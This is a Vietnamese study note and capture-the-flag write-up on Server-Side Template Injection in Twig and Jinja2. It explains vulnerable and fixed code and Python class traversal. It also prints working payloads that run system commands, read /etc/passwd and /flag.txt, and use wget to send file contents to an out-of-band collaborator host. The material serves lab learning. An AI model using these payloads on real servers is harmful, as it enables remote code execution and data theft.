> Server-Side Template Injection (SSTI)

**Template Engine** là thư viện trong lập trình Web để tách biệt phần **giao diện** và **xử lý logic**. Giúp tạo những nội dung động khác nhau nhưng dùng chung một mẫu (Template)

VD:
MoveApp viết cho tất cả những ai sử dụng MoveApp, còn Jane chính là tên tài khoản mà mình đăng kí MoveApp
![image](https://hackmd.io/_uploads/SyTgpqBOlg.png)
Vậy thì việc sử dụng lại nội dung và thay thế phần còn thiếu (Jane) --> Ta gọi đó là template

Giống như XML, muốn xử lý XML ta cần phải có XML Parser. Khi xử lý JSON thì cần phải có JSON Parser,...PDF Parser,...
-->Template Engine
Template Engine sẽ nhận đầu vào gồm Data (Phần xử lý logic) và Template (định nghĩa các ô trống còn thiết). Sau đó Template Engine sẽ xử lý (cộng chuỗi, viết hoa/thường,...) và thu được Result Document (Trộn data và Template lại với nhau)
![image](https://hackmd.io/_uploads/HJAkp5r_el.png)
![image](https://hackmd.io/_uploads/SkuaRqHdxx.png)

**Template Engine phổ biến**
+) **Python**:
* Jinja2 (được dùng trong Flask)
* Django Template Language (Django Framework)
+) **JavaScript**:
* EJS
* Pug (trước đây là Jade)
* Handlebars
+) **PHP**:
* Twig
* Smarty
* Blade (Laravel Framework)
+) **Java**:
* Thymeleaf
* Freemarker (hay dùng với Spring Boot Framework)
* Velocity
* Handlebars Java
* Pebble
+) **NodeJS**:
* Marko
+) **Ruby**:
* ERB
-->SSTI: Inject các syntax của Template Engine vào trong BackEnd. Và muốn biết được nó là dạng Engine nào --> Test Blackbox hoặc Whitebox
![image](https://hackmd.io/_uploads/By4smorOee.png)
Càng sử dụng phổ biến --> Mức độ xảy ra lỗ hổng cũng tăng lên

Tìm hiểu một vài Framework phổ biến
**A. Twig (PHP)**
 
+) Hiển thị giá trị của biến hoặc biểu thức cơ bản
`Welcome {{username}}` //output: `Welcome Hieu`
`{{5 + 5}}` //Output: `10`
+) Gọi hàm hoặc phương thức có sẵn
`{{"hello, world"|upper}}`
upper là 1 hàm filter có sẵn trong Twig Engine, dùng để in hoa chuỗi "HELLO, WORLD"
`{{user.getName()}}` 
Nếu Object user có tồn tại phương thức `getName()`, nó sẽ được gọi và thực thi
+) Xử lý các điều kiện (if else) cơ bản
`{{role == 'admin'?'Welcome, Admin':'Welcome, User'}}`

> Chall:Twig Playground
> URL: https://battle.cookiearena.org/challenges/web/twig-playground

`https://hacktricks.boitatech.com.br/pentesting-web/ssti-server-side-template-injection`
`{{['ls']|filter('system')}}`
`{{['cat /flag.txt']|filter('system')}}`
![image](https://hackmd.io/_uploads/ryQUrhBdle.png)
![image](https://hackmd.io/_uploads/rJhvH3rOee.png)
![image](https://hackmd.io/_uploads/BkA0Nnrdgx.png)
-->flag: `CHH{Tw1g_Pl4ygrOund_e52b5bcda73afdc5ed61ec33bdc6a018}`

Tham khảo:
`https://symfony.com/doc/current/reference/twig_reference.html`
`https://twig.symfony.com/`
`https://twig.stapps.io/`
Khai thác SSTI trên Twig -->để ý version, và syntax của nó 

> Chall: Hello Twig


![image](https://hackmd.io/_uploads/SJYqNV8_xe.png)
![image](https://hackmd.io/_uploads/SkvySVLuex.png)
```
<?php
  include_once('./ignore/design/design.php');
  $design = Design(__FILE__, 'Simple Twig Template');

  require_once 'vendor/autoload.php';

  use Twig\Environment;
  use Twig\Loader\ArrayLoader;

  // Nhận input từ query string ?name=<input>
  $name = isset($_GET['name']) ? $_GET['name'] : 'Guest';

  // Khởi tạo template
  $templates = array(
    'hello' => "{{ trans('hello') }} ". $name,
  );

  $translations = [
    'hello' => 'Xin chào',
    'bye' => 'Tạm biệt'
  ];
  
  // Khởi tạo loader và engine của Twig. Sử dụng template vừa tạo
  $loader = new ArrayLoader($templates);
  $twig = new Environment($loader);

  // Đăng ký một hàm PHP trong Twig Template
  $twig->addFunction(new \Twig\TwigFunction('run', function ($cmd) {
      return shell_exec($cmd);
  }));
  $twig->addFunction(new \Twig\TwigFunction('trans', function ($key) use ($translations) {
      return $translations[$key] ?? $key;
  }));
  $twig->addFunction(new \Twig\TwigFunction('dump', function ($var) {
    return '<pre>' . htmlspecialchars(print_r($var, true)) . '</pre>';
  }));
  
  // Thực hiện render template với giá trị của $name
  $messsage = $twig->render("hello");
?>
<html>
  <head>
    <title>Simple Twig Template</title>
  </head>
  <body>
    <div>
      <?php if (isset($messsage)) { echo $messsage; } ?>
    </div>
    <div>
        <form action="/index.php" method="GET">          
            <div class="form-group">
                <label for="name">Your Name</label>
                <input type="text" class="form-control" id="name" name="name">
            </div>
            <button type="submit" class="btn btn-primary">Submit</button>
        </form>
    </div>
    <div>
      <?php echo $design; ?>  
    </div>    
  </body>
</html>

```

Ta có thể thấy đoạn code cho phép ta truyền dữ liệu vào biến `$_GET['name']` và ko có filter gì cả. Sau đó nó sẽ hiển thị 
```
$templates = array(
    'hello' => "{{ trans('hello') }} ". $name,
);
```
Value của hello là truyền vào `{{trans('hello')}}` và nối với dữ liệu biến `$name`
Ta nhìn xuống ở chỗ 
```
$twig->addFunction(new \Twig\TwigFunction('trans', function ($key) use ($translations) {
      return $translations[$key] ?? $key;
  }));
```
Ta có thể thấy nếu gọi `{{trans($key)}}` thì nó sẽ trả về cho ta `$translations[$key]`. 
```
$translations = [
    'hello' => 'Xin chào',
    'bye' => 'Tạm biệt'
  ];
  
```
Với `$key = 'hello'` -->trả về 'Xin chào'
Với `$key = 'bye'` -->trả về 'Tạm biệt'
Ta thử truyền dữ liệu vào biến `$name` là `{{trans('bye')}}`
![image](https://hackmd.io/_uploads/H1WUGlUule.png)

Vậy áp dụng như thế, ta nhìn vào đoạn code cho phép thực thi shell_exec
```
$twig->addFunction(new \Twig\TwigFunction('run', function ($cmd) {
      return shell_exec($cmd);
  }));
```
Nếu ta viết là `{{run($cmd)}}` thì nó sẽ trả về cho ta giá trị sau khi thực thi lệnh `shell_exec($cmd)`
Sau khi trả về giá trị đó xong, nó sẽ thực hiện render template với giá trị của $name (để ý chỗ truyền vào trong render là 'hello', tôi đoán nó là key 'hello' của `$template`, vì `$loader` khởi tạo một mảng từ `$templates`, và `$twig` sử dụng chính `$loader` để tạo Object Environment) và in ra màn hình
![image](https://hackmd.io/_uploads/HkroXx8deg.png)

OK vậy ta có `$name` sẽ mang giá trị là `{{run('cat /flag.txt')}}`
![image](https://hackmd.io/_uploads/S15rrl8_le.png)
-->Flag: `CHH{SSTI_PHP_S1mpl3Twig_3b65ffd99ab961e81aef41d0b62b0f10}`

**B. Jinja (Python)**

Tất cả mọi thứ trong Python đều là Object
+) Hiển thị giá trị của biến hoặc biểu thức cơ bản
`Welcome {{username}}` -->output: `Welcome Hieu`
`{{5 + 5}}` -->output: `10`
+) Gọi hàm hoặc phương thức có sẵn
`{{"Hello, World!".upper()}}`
-->Vì "Hello World" là 1 string, nên nó sẽ có đầy đủ các phương thức của object string. Ví dụ phương thức `upper()`, `split()`, `lower()`,...
`{{"Harry" | upper}}`
-->Gọi filter Upper function được hỗ trợ sẵn bởi Jinja2 để viết in hoa HARRY
+) Truy cập các biến Global của Framework
`config`
--> "config" là 1 biến Global mặc định của Framework Flask. Lưu các thông tin

Tham khảo:
`https://flask.palletsprojects.com/en/stable/config/`
`https://jinja.palletsprojects.com/en/stable/templates/`
`https://realpython.com/primer-on-jinja-templating/`
`https://www.programiz.com/python-programming/methods/string/lower`

![image](https://hackmd.io/_uploads/B1TeKN8dlg.png)

**Xử lý Logic (Backend)**
```
from flask import Flask, render_template

app = Flask(__name__)

@app.route('/')
def home():
    user_name = "Alice"
    tasks = ["Bye groceries",
             "Read a book",
             "Write code"]
    return render_template('index.html',
                            user_name = user_name,
                            tasks = tasks)

if __name__ == '__main__':
    app.run(debug=True)
```

**HTML Template (index.html)**
```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Welcome</title>
</head>
<body>
    <h1>Hello, {{user_name}}!</h1>
    <p>Here is a list of your tasks:</p>
    <ul>
        {% for task in tasks %} // {% ... %} để viết lệnh (VD dùng vòng lặp For Each)
            <li>{{task}}</li>
        {% endfor %} //{{...}} để in nội dung trong template ra output
    </ul>
</body>
</html>
```

**Kết quả trên trình duyệt**
```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Welcome</title>
</head>
<body>
    <h1>Hello, Alice!</h1>
    <p>Here is a list of your tasks:</p>
    <ul>
        <li>Buy groceries</li>
        <li>Read a book</li>
        <li>Write code</li>
    </ul>
</body>
</html>
```

>Chall: What is your name?
>URL: https://battle.cookiearena.org/challenges/web/what-is-your-name

Cách phân biệt Twig (PHP) và Jinja2 (Python)
`{{7*'7'}}` -->output: `49` do PHP tự động chuyển chuỗi về giá trị số để thực hiện biểu thức
`{{7*'7'}}` -->output: `7777777` do Python sẽ in ra chuỗi '7' 7 lần
![image](https://hackmd.io/_uploads/ryAvMCL_gx.png)

```
if os.path.exists("/flag.txt"):
    with open("/flag.txt", "r") as file:
        app.config['FLAG'] = file.read().strip()
else:
    app.config['FLAG']="CHH{ThiS_i5_YOur_FaKE_fLaG}"

@app.route('/hello')
def hello():
    user_input = request.args.get('name')
    message = f"Hello {user_input}!" //{...}-->in ra biến của Python chứ ko phải render template
    return render_template_string(message)
```

4 cách viết của Python:
```
def hello():
    user_input = "aaaaa"
    message = f"Hello {user_input}!"
    message = "Hello" + user_input + "!"
    message = "Hello %s!" % user_input
    message = "Hello {0}!".format(user_input)
    print(message)
```

Vì ở chỗ `{user_input}`, nó sẽ render template nội dung ta nhập vào, nó có thể là 1 biến, 1 biểu thức,...
Và hãy để ý biến Global `config['FLAG']`
Ta thấy nếu đường dẫn /flag.txt tông tại-->biến Global `config['FLAG']` sẽ được gán giá trị là nội dung của file `flag.txt` (config là 1 mảng gồm rất nhiều giá trị, trong đó có 1 giá trị ứng với key `FLAG`)
`strip()` -->cắt kí tự xuống dòng và khoảng trắng 2 bên
Với payload: `?name={{config}}` nó sẽ in ra toàn bộ nội dung của dictionary `config`
![image](https://hackmd.io/_uploads/BkVzVRI_ex.png)
Với payload: `?name={{config.keys()}}` nó sẽ in ra toàn bộ key của dictionary (sử dụng phương thức `keys`)
![image](https://hackmd.io/_uploads/Sk0uBAU_le.png)
Thấy có key `FLAG` --> Payload: `?name={{config.get('FLAG')}}`
![image](https://hackmd.io/_uploads/H1-sS0IOxx.png)
hoặc `?name={{config.FLAG}}`
hoặc `?name={{config['FLAG']}}`
![image](https://hackmd.io/_uploads/B1CW-AUdxg.png)
-->Flag: `CHH{SSTI_Fl4sk_3nv1rOnmENt_fe2d7ade322734b52092357f983ef7bb}`

![image](https://hackmd.io/_uploads/BJC2U08Oeg.png)
Ở đoạn code an toàn, ta thấy `user_input` sẽ được truyền vào sẵn `{{}}` luôn và ko có chữ `f` ở đầu chuỗi.
Jinja quy định tất cả những gì ghi trong dấu ngoặc nhọn (có sẵn) thì nó sẽ auto escape data đi, tức những dấu ngoặc nhọn ta truyền vào sẽ được escape đi
![image](https://hackmd.io/_uploads/By3CyJvOgl.png)
-->Nó ko còn là 1 syntax string của template engine nữa 
![image](https://hackmd.io/_uploads/rJIOe1wdll.png)
**Kết luận**: Khi chúng ta lập trình xử lý template, ta ko cho người dùng chủ đích tạo ra template string để xử lý
Như có thể thấy ở ví dụ Code ko an toàn, người dùng tự tạo template. Còn ở ví dụ Code an toàn, template đã được định nghĩa sẵn, việc còn lại của người dùng chỉ là đưa input vào thôi

**Server-Side Template Injection** được xếp vào loại **Technical Vulnerability**
![image](https://hackmd.io/_uploads/rJZnW1POll.png)
![image](https://hackmd.io/_uploads/SkBWfJv_gx.png)

Giá trị bị Reflect --> XSS hoặc SSTI
XSS --> (Client-Side) HTML và Javascript
    --> Lấy Cookie hoặc giả mạo hành vi người dùng
SSTI --> (Server-Side) Template của từng loại ngôn ngữ
     --> Ngoài việc đọc biến nội bộ, có thể truy cập các file và các thành phần bên ngoài hệ thống -->RCE được

```
            XSS                   |                SSTI
+) Mã khai thác độc hại sẽ được   | +) Mã khai thác độc hại sẽ được
+) Mã khai thác độc hại sẽ được   | +) Mã khai thác độc hại sẽ được
chèn và thực thi ở phía giao diện | thực thi phía Server-Side trước
của người dùng (trình duyệt)      | khi trả về giao diện của người dùng
+) Ngôn ngữ được chèn: HTML & JS  | +) Ngôn ngữ được chèn: Tuỳ vào ngôn               
                                  | ngữ lập trình và template engine đang
                                  | sử dụng
+) Ảnh hưởng tới Client-Side:     | +) Ảnh hưởng tới Server-side:
* Thay đổi HTML DOM               | * Truy cập vào các biến, data, logic          
* Đánh cắp Cookie, Session ID     | trong mã nguồn hoặc chương trình  
                                    đang chạy
* Giả mạo hành vi của người dùng  | * Truy cập vào file trong hệ thống
(CSRF)      
* Chuyển hướng người dùng sang    | * Hoặc thực thi lệnh của hệ điều hành
các liên kết độc hại              |
```

![image](https://hackmd.io/_uploads/H1OI21vdee.png)
Ta thấy Python-Flask(Jinja2), PHP-Laravel(Blade), Javascript-EJS, là những template được sử dụng phổ biến
-->để rút ngắn thời gian học, học những cái nào phổ biến nhất

**Tìm kiếm lỗ hổng SSTI**
* Step 1 (Detect): Xác định các tham số mà giá trị của nó bị Reflected trong Response (JSON Response, HTML Front-end, Nội dung Email,...). Giống với việc tìm lỗi XSS
* Step 2 (Indentify): Sử dụng Payload đặc thù để xác định Template Engine. Giống như việc xác định DBMS trong lỗ hổng SQL Injection
* Step 3 (Exploit): Khai thác
![image](https://hackmd.io/_uploads/SJp1fxvOge.png)
![image](https://hackmd.io/_uploads/B1iGfePdeg.png)
 
 **Những loại Server Side Template Injection**
 
 +) **Non-persistent**
 * Dữ liệu được gửi trong HTTP Request và được xử lý ngay lập tức
 * Dữ liệu chỉ tồn tại trong thời gian Backend xử lý (Dữ liệu ko được lưu trữ lại)
 * Kết quả được Reflected trực tiếp qua giao diện hoặc API
 VD: 
 ```
 @app.route('/greet')
 def greet():
     username = request.args.get('name')
     return render_template_string(f"Hello, {username}!")
 ```
 +) **Persistent**
 * Dữ liệu được lưu trữ trong cơ sở dữ liệu hoặc file trên hệ thống
 * Dữ liệu được render (xử lý) mỗi khi truy cập
 * Thường xuất hiện trong các Submited Form, Bình luận, Nội dung thông báo, hoặc hệ thống CMS
 VD:
 ```
 @app.route('/submit_comment', methods=['POST'])
 def submit_comment():
     comment = request.form['comment']
     comments.append(comment)
     return "Comment submitted!"
     
@app.route('/show_comments')
def show_comments():
    return render_template_string("<br>".join(comments))
 ```
 +) **Blind**
 * Không hiển thị dữ liệu sau khi submit
 * Thường xuất hiện trong các hệ thống ghi log, email templates
 * Khó khai thác, thường bị bỏ sót và cần phải tìm cách nhận biết bằng Out-of-band, thời gian, thông báo lỗi,...
 * Nên khai thác Blind XSS trước, sau khi bị mới thử Blind SSTI
VD:
```
@app.route('/submit_feedback', methods=['POST'])
def submit_feedback():
    feedback = request.form['feedback']
    render_template_string("Feedback received:" + feedback)
    return "Thanks for your feedback!"
```

**Tính kế thừa trong lập trình hướng đối tượng**

```
class A:
    def process(self):
        print("Process from A")

class B(A):
    def process(self):
        print("Process from B")

class K:
    def process(self):
        print("Process from K")

class C(A):
    def process(self):
        print("Process from C")

class D(B, C):
    pass
```

* Tính kế thừa (Inheritance) cho phép xây dựng các Class mới trên cơ sở của class cha
* Class mới (con) sẽ được kế thừa các thuộc tính và phương thức của Class cha
* Nó tương tự một đứa trẻ sẽ ké thừa các đặc điểm như màu da, màu tóc,...

**Method Resolution Order (MRO) trong Python**

MRO (Method Resolution Order) là cách để xác định thứ tự mà các Class được triệu hồi để gọi phương thức hoặc thuộc tính

```
#Kiểm tra thứ tự MRO
print(D.__mro__)
print(D.mro())
```
![image](https://hackmd.io/_uploads/S1w-izP_le.png)
Những dấu `__` là những method, hay những phương thức đặc biệt trong mỗi class của python

Thứ tự MRO của lớp D là: **D -> B -> C -> A -> K -> Object**
* Lớp D kế thừa B và C, nên thứ tự tìm kiếm bắt đầu từ B (tìm hết xem từ B nó kế thừa những cái nào) rồi tới C (nó giống cây nhị phân vậy, tìm hết một nhánh rồi đến nhánh tiếp theo)
* Nếu không tìm thấy phương thức hoặc thuộc tính trong B hoặc C, nó tiếp tục tìm trong lớp A và K
```
d = D()
d.process()
```
![image](https://hackmd.io/_uploads/Syr16Gvdlg.png)

Khi gọi `d.process()`:
* Python sẽ đi tìm các phương thức
* Phát hiện phương thức xuất hiện ngay ở class B đầu tiên
* Thực thi B.process()

Nếu phương thức process() ko có trong B, nó sẽ tìm xem B kế thừa Class nào và tìm trong Class đó có phương thức process() hay ko
![image](https://hackmd.io/_uploads/SkA36zwugg.png)

**Python, Java, Ruby, PHP, NodeJS, .NET, Go, Perl** đều có khả năng lập trình hướng đối tượng --> hỗ trợ tính kế thừa. Các Class con có thể kế thừa thuộc tính và phương thức từ lớp cha

Khi khai thác SSTI, bắt buộc phải quan tâm tới **tính kế thừa** (inheritance) của **đối tượng** (object). Vì nó sẽ giúp Hacker mở ra cơ hội **khai thác sâu hơn** thông qua việc **truy cập Class và Method nhạy cảm**

Từ một đối tượng đơn giản như string (str) hoặc danh sách (list), Hacker có thể **truy ngược lên Class cha** hoặc **Class Object**(gốc) để **khám phá** các Class hoặc Method nhạy cảm
* Trong Python, mọi lớp đều kế thừa từ object
* Thông qua kế thừa, duyệt **subclass** của lớp object để tìm các Class nhạy cảm

Step 1:
`{{".__class__.__mro__}}"`
![image](https://hackmd.io/_uploads/SJUYzQDuxg.png)

Giải thích: 
`''` -->Tạo ra một đối tượng đơn giản là một chuỗi rỗng (str)
`class` --> trả về class của đối tượng hiện tại (ở đây là ""), trả về địa chỉ của class đó ở trong bộ nhớ của hệ thống
Gọi tiếp `.mro()` để in ra gia phả :))
--> `(<class 'str'>, <class 'object'>)`

`{{[].__class__.__mro__}}`
![image](https://hackmd.io/_uploads/ByFDXQvuge.png)

Giải thích:
`[]` --> Tạo ra một đối tượng đơn giản là một danh sách rỗng (list)
--> `(<class 'list'>, <class 'object'>)` :Có kế thừa các thuộc tính, phương thức của class Object

Step 2:
Truy hồi về ông tổ :))
`{{''.__class__.__mro__[1]}}`

![image](https://hackmd.io/_uploads/rkTDEmPOll.png)

Giải thích:
`__mro__` trả về một danh sách các đối tượng. Truy cập vào đối tượng thứ nhất là Object (ông tổ)
-->`<class 'object'>`

Step 3:
`{{''.__class__.__mro__[1].__subclasses__()}}`

Giải thích:
`__subclasses__()` là phương thức của class object. Nó sẽ trả về danh sách các class con của object
![image](https://hackmd.io/_uploads/r1-j8mw_lx.png)
![image](https://hackmd.io/_uploads/H1x9L7Dulx.png)
`<class 'os._wrap_close>'` là một class nhạy cảm có khả năng thực thi câu lệnh hệ điều hành

Step 4:
`''.__class__.__mro__[1].__subclasses__()[160].__init__.__globals__`
![image](https://hackmd.io/_uploads/S1lI37Pdgx.png)
![image](https://hackmd.io/_uploads/ByNu3Qvuex.png)
Ta tìm được `os._wrap_close` là phần tử thứ 161, tức đối với mảng subclasses nó là 160
![image](https://hackmd.io/_uploads/ByKanXvdex.png)

Giải thích:
* **wrap_close** nằm ở vị trí thứ 160 trong danh sách Class trả về
* `.__init__.__globals__` --> truy cập vào hàm `__init__` của lớp **_wrap_close** và lấy dictionary **globals**
* Dictionary **globals** là 1 danh sách từ điểm gồm các hàm mà `_wrap_close` hỗ trợ
![image](https://hackmd.io/_uploads/H1diG4vOlg.png)

![image](https://hackmd.io/_uploads/SJe6WEvdxg.png)

Vì globals là dạng từ điển --> mình có thể tìm nó theo keys
```
''.__class__.__mro__[1].__subclasses__()[160].__init__.__globals__.keys()
```
![image](https://hackmd.io/_uploads/SkhOpNv_lx.png)

![image](https://hackmd.io/_uploads/rJrWNNwOxx.png)

Tìm hàm **system** trong dictionary `__global__` (được import từ module **os**)
![image](https://hackmd.io/_uploads/ByMuNNDOgl.png)
![image](https://hackmd.io/_uploads/rJnhENDOgx.png)


**Khai thác**

File `app.py`
```
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route("/")
def home():    
    try:
        client_ip = request.headers.getlist("X-Forwarded-For")[0].split(':')[0]
    except:
        client_ip = None
    if not client_ip:
        client_ip = request.remote_addr
    message = f"This page is being accessed from the remote address: {client_ip}"    
    return render_template_string(message)
    ## Fix Server Side Template Injection
    # message = "This page is being accessed from the remote address: {{client_ip}}"
    # return render_template_string(message, client_ip=client_ip)

if __name__ == "__main__":
    app.run(debug=True, host='0.0.0.0', port=1337)
```
Ta thấy có Reflect giá trị `X-Forwarded-Host`
![image](https://hackmd.io/_uploads/ryKlKbvOgx.png)

`{{''.__class__.__mro__[1].__subclasses__()}}`
![image](https://hackmd.io/_uploads/rkXYCQvuel.png)
![image](https://hackmd.io/_uploads/SklrHNwuxl.png)
![image](https://hackmd.io/_uploads/HJ7PHEPdlx.png)
thấy được `os._wrap_close` ở dòng thứ 128 --> nó là phần tử thứ 127 trong mảng subclasses
`{{''.__class__.__mro__[1].__subclasses__[127]()}}`
![image](https://hackmd.io/_uploads/ryNLUVPulx.png)
`{{''.__class__.__mro__[1].__subclasses__()[127].__init__.__globals__}}`
![image](https://hackmd.io/_uploads/rkrWd4Puel.png)
![image](https://hackmd.io/_uploads/ry-UuVvOxg.png)
![image](https://hackmd.io/_uploads/ryCP_4Pdxg.png)
Thử đọc file nhưng mà nó ko trả về dòng đầu nội dung file, nên đành dùng Out-of-band
```
X-Forwarded-For:{{''.__class__.__mro__[1].__subclasses__()[127].__init__.__globals__['system']('wget "bt8qlhqxr7u99fzo2uhiktglico3cv0k.oastify.com/?a=`cat /flag.txt`"')}}
```
![image](https://hackmd.io/_uploads/HkA0i4Duel.png)

![image](https://hackmd.io/_uploads/SJ2TsEDOxx.png)
Cách khác: 

Tận dụng việc Jinja2 có thể truy cập các thuộc tính và phương thức của đối tượng Python để "thoát ra" khỏi môi trường template và thực thi mã tùy ý.
Biến Global `config` đã được định nghĩa rồi, nên khi gọi ra thì nó sẽ có
![image](https://hackmd.io/_uploads/SyjeqWwdeg.png)

`X-Forwarded-For: {{config.__class__.__init__.__globals__['os'].popen('cat /etc/passwd').read()}}`
```
# Giả định "config" là một đối tượng từ điển của Flask
config = app.config

# Phân tích từng phần của câu lệnh Jinja2
# config.__class__
config_class = config.__class__

# config.__class__.__init__
init_function = config_class.__init__

# config.__class__.__init__.__globals__
globals_dict = init_function.__globals__

# config.__class__.__init__.__globals__['os']
os_module = globals_dict['os']

# os.popen('cat /etc/passwd')
command_output_stream = os_module.popen('cat /etc/passwd')

# .read()
file_content = command_output_stream.read()

# In kết quả
print(file_content)
```
![image](https://hackmd.io/_uploads/ryb0DWwulx.png)
`X-Forwarded-For: {{config.__class__.__init__.__globals__['os'].popen('cat /flag.txt').read()}}`
![image](https://hackmd.io/_uploads/rJRk_bDugx.png)

-->Flag:`CHH{S1mPl3_Jinja_SSST1_header_9516842e228965b017a442809404b915}`
